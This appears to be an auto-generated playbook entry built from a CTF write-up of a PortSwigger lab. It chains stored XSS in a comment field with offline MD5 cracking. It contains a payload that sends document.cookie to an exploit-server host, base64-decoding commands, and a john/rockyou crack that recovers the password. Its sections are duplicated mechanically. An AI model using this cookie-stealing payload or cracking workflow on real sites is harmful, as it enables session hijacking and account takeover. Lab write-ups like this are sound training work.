# Offline password cracking

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D1B7D22FBB1F7917`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/Authentication/Auth-10/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Authentication/Auth-10/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Offline password cracking! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Offline password cracking! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Offline password cracking and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)

## Tools

burpsuite, john

## Phases

### exploitation: Exploitation

Login page: Login as user wiener: Burp Suite HTTP history: As you can see, we have a new cookie called stay-logged-in. In the previous lab, we found that this cookie is encoded in base64, and the format is :: Home page: Let's look at one of those posts: In the bottom of the post, users can leave a comment. Let's try to trigger a XSS payload: Can confirm the Comment field is vulnerable to stored XSS. Armed with above information, we can steal users' cookies via the exploit server! Exploit server

Documented artifact:
alert(document.domain)

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Authentication]
└─# echo "d2llbmVyOjUxZGMzMGRkYzQ3M2Q0M2E2MDExZTllYmJhNmNhNzcw" | base64 -d 
wiener:51dc30ddc473d43a6011e9ebba6ca770
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Authentication]
└─# echo "Y2FybG9zOjI2MzIzYzE2ZDVmNGRhYmZmM2JiMTM2ZjI0NjBhOTQz" | base64 -d
carlos:26323c16d5f4dabff3bb136f2460a943
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Authentication]
└─# echo -n "carlos:26323c16d5f4dabff3bb136f2460a943" > carlos.hash

┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Authentication]
└─# john --wordlist=/usr/share/wordlists/rockyou.txt --format=Raw-MD5 carlos.hash
[...]
onceuponatime    (carlos)     
[...]

### exploitation: Exploitation (command 2)

Login page: Login as user wiener: Burp Suite HTTP history: As you can see, we have a new cookie called stay-logged-in. In the previous lab, we found that this cookie is encoded in base64, and the format is :: Home page: Let's look at one of those posts: In the bottom of the post, users can leave a comment. Let's try to trigger a XSS payload: Can confirm the Comment field is vulnerable to stored XSS. Armed with above information, we can steal users' cookies via the exploit server! Exploit server

Documented artifact:
document.location="https://exploit-0a5a00bf04bcabbec18d021e016f00be.exploit-server.net/exploit?" + document.cookie

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Authentication]
└─# echo "d2llbmVyOjUxZGMzMGRkYzQ3M2Q0M2E2MDExZTllYmJhNmNhNzcw" | base64 -d 
wiener:51dc30ddc473d43a6011e9ebba6ca770
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Authentication]
└─# echo "Y2FybG9zOjI2MzIzYzE2ZDVmNGRhYmZmM2JiMTM2ZjI0NjBhOTQz" | base64 -d
carlos:26323c16d5f4dabff3bb136f2460a943
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Authentication]
└─# echo -n "carlos:26323c16d5f4dabff3bb136f2460a943" > carlos.hash

┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Authentication]
└─# john --wordlist=/usr/share/wordlists/rockyou.txt --format=Raw-MD5 carlos.hash
[...]
onceuponatime    (carlos)     
[...]

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/Authentication/Auth-10/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Authentication/Auth-10/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
